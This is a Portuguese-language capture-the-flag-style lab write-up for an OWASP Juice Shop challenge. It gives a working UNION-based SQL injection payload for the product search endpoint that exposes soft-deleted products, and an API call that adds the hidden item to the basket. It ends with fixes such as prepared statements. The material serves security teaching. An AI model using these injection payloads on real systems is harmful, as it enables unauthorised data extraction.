---
sidebar_position: 10
title: "Missão 10 — Christmas Special: o produto escondido"
sidebar_label: "🎯  Missão 10 · Christmas Special"
description: "Décimo exercício do lab — UNION-based SQLi na busca de produtos para revelar itens com deletedAt (soft delete) e adicionar o Christmas Special à cesta via API — CWE-89, enumeração de colunas e extração por cima do filtro"
---

import Tabs from '@theme/Tabs';
import TabItem from '@theme/TabItem';

# Missão 10 — Christmas Special: o produto escondido

:::note Origem do conteúdo
Exercício prático — SQLi de **extração**: a busca `GET /rest/products/search?q=` filtra produtos deletados (`deletedAt IS NULL`). Um `UNION SELECT` por cima do filtro revela os itens escondidos — incluindo o Christmas Special — e a API deixa adicioná-lo à cesta.
:::

## Objetivo

Encontrar um produto "deletado" que o site nunca mostra e **colocá-lo na cesta** — cadeia completa: recon do erro → UNION → extração → ação na API.

**Conceitos envolvidos:** UNION-based SQLi, soft delete (`deletedAt`), enumeração de colunas, [CWE-89](https://cwe.mitre.org/data/definitions/89.html), OWASP **A03 — Injection**.

## Passo a passo

### 1 — Recon: provocar o erro

```http title="Uma aspa quebra a query — e o 500 vaza ela inteira"
GET /rest/products/search?q=test'
```

```json title="500 com o mapa do tesouro — query exposta"
{"error":{"sql":"SELECT * FROM Products WHERE ((name LIKE '%test'%' OR description LIKE '%test'%') AND deletedAt IS NULL) ORDER BY name"}}
```

Achados: input vai em **dois** `LIKE`, existe `AND deletedAt IS NULL` (o filtro que esconde o alvo), e `ORDER BY name` no final.

### 2 — UNION para ver os escondidos

```sql title="Payload — fecha parênteses, anexa consulta, comenta o filtro"
qwert')) UNION SELECT * FROM Products-- 
```

```http title="URL-encoded, pronto pro Repeater"
GET /rest/products/search?q=qwert%27))%20UNION%20SELECT%20*%20FROM%20Products--%20
```

- `qwert` → termo que não acha nada (limpa a primeira query)
- `'))` → fecha a aspa + os dois parênteses
- `UNION SELECT *` → traz a tabela inteira — `*` resolve a contagem de colunas automaticamente
- `--` → comenta o resto: **mata o `deletedAt IS NULL` e o `ORDER BY`**

### 3 — Identificar o alvo

A resposta traz todos os produtos — procure `"deletedAt"` preenchido:

```json title="id 10 — o alvo (imagem até quebrada, ninguém ia achar)"
{"id":10,"name":"Christmas Super-Surprise-Box (2014 Edition)","deletedAt":"2014-..."}
```

### 4 — Colocar na cesta **e concluir o pedido**

```http title="A UI nunca mostra — a API aceita"
POST /api/BasketItems
{"ProductId":10,"BasketId":6,"quantity":1}
```

`201` → `/#/basket` → o Christmas Special aparece. ⚠️ **Mas não basta**: a descrição do desafio pede *"order"* — precisa **fechar o checkout** (adicionar saldo na `/#/wallet` se faltar) → só aí o desafio resolve ✓

A lição: o Juice Shop marca quando o **efeito se completa**, não o acesso — mesmo critério do Payback Time.

## Erros comuns na estrada

| Sintoma | Causa | Ajuste |
|---|---|---|
| `200` vazio | `''` (aspa escapada, não fecha string) | uma aspa só: `'` ou `%27`, não os dois |
| `500` columns mismatch | UNION com menos colunas que o `SELECT *` | `UNION SELECT *` ou enumere com `NULL,NULL,...` |
| `401` no POST | header com placeholder | `Bearer` + JWT real, sem texto extra |

## M09 × M10 — a escalada do SQLi

| | M09 (Bender) | M10 (Christmas) |
|---|---|---|
| Objetivo | autenticação | **extração** |
| Técnica | `'--` comenta resto | `'))` + `UNION SELECT` |
| O que leva | um login | **a tabela toda** |

<Tabs>
  <TabItem value="defesa" label="🛡️ Defesa — como corrige" default>

- **Prepared statements** — o dado do usuário nunca entra na string SQL (causa raiz de TODA a família)
- Erros SQL nunca voltam pro cliente — log interno, `500` genérico na resposta
- Soft delete deveria ser `WHERE deleted_at IS NULL` numa **view** ou regra de acesso — não confiável como filtro de query injetável

```ts title="Defesa em código — parâmetro, não concatenação"
db.query("SELECT * FROM Products WHERE name LIKE ? AND deletedAt IS NULL",
         [`%${q}%`]);   // q vira dado, nunca código
```

  </TabItem>
</Tabs>

## O que anotar depois

- [ ] UNION SQLi: mesmo número de colunas dos dois lados — enumeração com `NULL,NULL,...`
- [ ] Erros `500` com query = info disclosure — amigo do atacante, vergonha do dev
- [ ] Soft delete é filtro, não remoção — dados "deletados" continuam no banco e legíveis
- [ ] "A UI não mostra" ≠ "a API não aceita" — sempre teste a camada por baixo

## Referências oficiais

- [CWE-89 — SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- [PortSwigger — UNION attacks](https://portswigger.net/web-security/sql-injection/union-attacks)
- [OWASP Top 10 — A03 Injection](https://owasp.org/Top10/A03_2021-Injection/)
- [Pwning the Juice Shop — soluções](https://pwning.owasp-juice.shop/companion-guide/latest/appendix/solutions.html)
